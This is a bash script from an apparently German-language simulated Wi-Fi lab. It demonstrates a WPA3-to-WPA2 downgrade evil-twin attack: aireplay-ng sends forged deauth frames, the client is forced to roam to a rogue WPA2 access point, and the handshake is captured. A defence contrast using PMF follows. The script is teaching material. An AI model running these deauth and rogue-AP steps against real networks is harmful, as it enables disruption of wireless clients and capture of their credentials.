#!/usr/bin/env bash
# STAGE 4 — Downgrade (Akt 2, Teil 2): gefaelschte Deauths -> Client auf WPA2
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4 — Downgrade-Angriff: Deauth -> Roaming -> WPA2 (Evil Twin)"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Ziel-AP (WPA3/Transition): $TGT_BSSID  (Kanal $CH_TARGET)"
echo "[*] Rogue-AP (nur WPA2)     : $ROGUE_BSSID (Kanal $CH_ROGUE)"
echo "[*] Client                  : $CLI_MAC"
echo

echo "[*] Sende gefaelschte Deauth-Frames an den Client (PMF ist optional -> wirkt) ..."
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$TGT_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON1" || true

sleep 2
echo "[*] Client-Status direkt nach Deauth:"
client_status
echo

# ----------------------------------------------------------------------------
# HINWEIS ZUR EHRLICHKEIT DER SIMULATION:
# Reines mac80211_hwsim modelliert KEINE Signalstaerke/Pfadverluste. Deshalb
# waehlt der Client nach dem Deauth nicht automatisch "den staerkeren" Rogue-AP.
# Wir stossen das Roaming zum Rogue-BSSID daher deterministisch an, um das
# ERGEBNIS (die heruntergestufte WPA2-Assoziation + 4-Way-Handshake) zu zeigen.
# Die signalstaerke-getriebene Variante ist Layer 2 (wmediumd, siehe README).
# ----------------------------------------------------------------------------
echo "[*] Loese Neu-Scan aus und erzwinge Roaming zum Rogue-AP (WPA2) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" scan >/dev/null 2>&1 || true
sleep 4
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" roam "$ROGUE_BSSID" >/dev/null 2>&1 || true

echo "[*] Warte auf (Wieder-)Assoziation ..."
for i in $(seq 1 15); do
  state=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')
  [[ "$state" == "COMPLETED" ]] && break
  sleep 1
done

echo
echo "[+] Client-Status nach dem Angriff:"
client_status
echo
km=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
bssid=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
if [[ "$km" == "WPA-PSK" && "${bssid,,}" == "${ROGUE_BSSID,,}" ]]; then
  echo "[+] DOWNGRADE VOLLZOGEN: key_mgmt=WPA-PSK am Rogue-BSSID."
  echo "    Vorher SAE (WPA3), jetzt WPA2-PSK -> der WPA2-4-Way-Handshake liegt in $CAP_CH6."
else
  echo "[i] key_mgmt=$km, bssid=$bssid — ggf. hat der Client wieder den Ziel-AP gewaehlt."
  echo "    Skript erneut laufen lassen oder Layer-2 (wmediumd) fuer echtes Signal-Roaming nutzen."
fi
echo
echo "    Weiter mit: sudo ./05_pmf_contrast.sh   (Verteidigungs-Kontrast)"
